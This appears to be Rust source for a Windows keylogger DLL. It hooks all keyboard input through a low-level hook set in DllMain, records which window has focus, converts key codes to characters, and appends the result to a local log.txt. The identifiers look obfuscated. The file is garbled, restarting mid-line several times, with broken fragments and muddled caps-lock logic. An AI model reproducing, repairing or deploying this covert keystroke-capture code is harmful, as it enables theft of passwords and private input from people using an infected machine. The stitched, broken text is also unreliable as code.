use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn x4(x5: i32, x6: WPARAM, x7: LPARAM) -> LRESULT {
    if x5 == HC_ACTION {
        let x8 = &*(x7 as *const KBDLLHOOKSTRUCT);
        if x6 == WM_KEYDOWN as usize  || x6 == WM_SYSKEYDOWN as usize {
            let x9 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let x10 = GetForegroundWindow();
            if x10 != x2 {
                x2 = x10;

                let mut x11 = vec![0u16; 256];
                GetWindowTextW(x10, x11.as_mut_ptr(), 256);
                let x12 = String::from_utf16_lossy(&x11);
                x13(&format!("\n\n[Window: {}]\n", x12.trim_end_matches('\0')));
            }

            let x14 = match x8.vkCode as i32 {
                0x41 => if x9 { if x1 { "A" } else { "a" } } else { if x1 { "A" } else { "a" } },
                0x42 => if x9 { if x1 { "B" } else { "b" } } else { if x1 { "B" } else { "b" } },
                0x43 => if x9 { if x1 { "c" } else { "C" } } else { if x1 { "C" } else { "c" } },
                0x44 => if x9 { if x1 { "d" } else { "D" } } else { if x1 { "D" } else { "d" } },
                0x45 => if x9 { if x1 { "e" } else { "E" } } else { if x1 { "E" } else { "e" } },
                0x46 => if x9 { if x1 { "f"use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn x4(x5: i32, x6: WPARAM, x7: LPARAM) -> LRESULT {
    if x5 == HC_ACTION {
        let x8 = &*(x7 as *const KBDLLHOOKSTRUCT);
        if x6 == WM_KEYDOWN as usize  || x6 == WM_SYSKEYDOWN as usize {
            let x9 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let x10 = GetForegroundWindow();
            if x10 != x2 {
                x2 = x10;

                let mut x11 = vec![0u16; 256];
                GetWindowTextW(x10, x11.as_mut_ptr(), 256);
                let x12 = String::from_utf16_lossy(&x11);
                x13(&format!("\n\n[Window: {}]\n", x12.trim_end_matches('\0')));
            }
            
        }
    }
    CallNextHookEx(x3, x5, x6, x7)
}

fn x13(x14: &str) {
    let mut x15 = OpenOptions::new()
        .append(true)
        .create(true)
        .open("log.txt")
        .unwrap();
    x15.write_all(x14.as_bytes()).unwrap();
}

#[no_mangle]
pub extern "system" fn DllMain(
    hModule: winapi::shared::minwindef::HMODULE,
    dwReason: u32,
    lpReserved: *mut std::os::raw::c_void,
) -> bool {
    if dwReason == 1 {
        unsafe {
            x3 = SetWindowsHookExW(
                winapi::um::winuser::WH_KEYBOARD_LL,
                Some(x4),
                GetModuleHandleW(std::ptr::null()),
                0,
            );
        }
    } else if dwReason == use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn x4(x5: i32, x6: WPARAM, x7: LPARAM) -> LRESULT {
    if x5 == HC_ACTION {
        let x8 = &*(x7 as *const KBDLLHOOKSTRUCT);
        if x6 == WM_KEYDOWN as usize  || x6 == WM_SYSKEYDOWN as usize {
            let x9 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let x10 = GetForegroundWindow();
            if x10 != x2 {
                x2 = x10;

                let mut x11 = vec![0u16; 256];
                GetWindowTextW(x10, x11.as_mut_ptr(), 256);
                let x12 = String::from_utf16_lossy(&x11);
                x13(&format!("\n\n[Window: {}]\n", x12.trim_end_matches('\0')));
            }
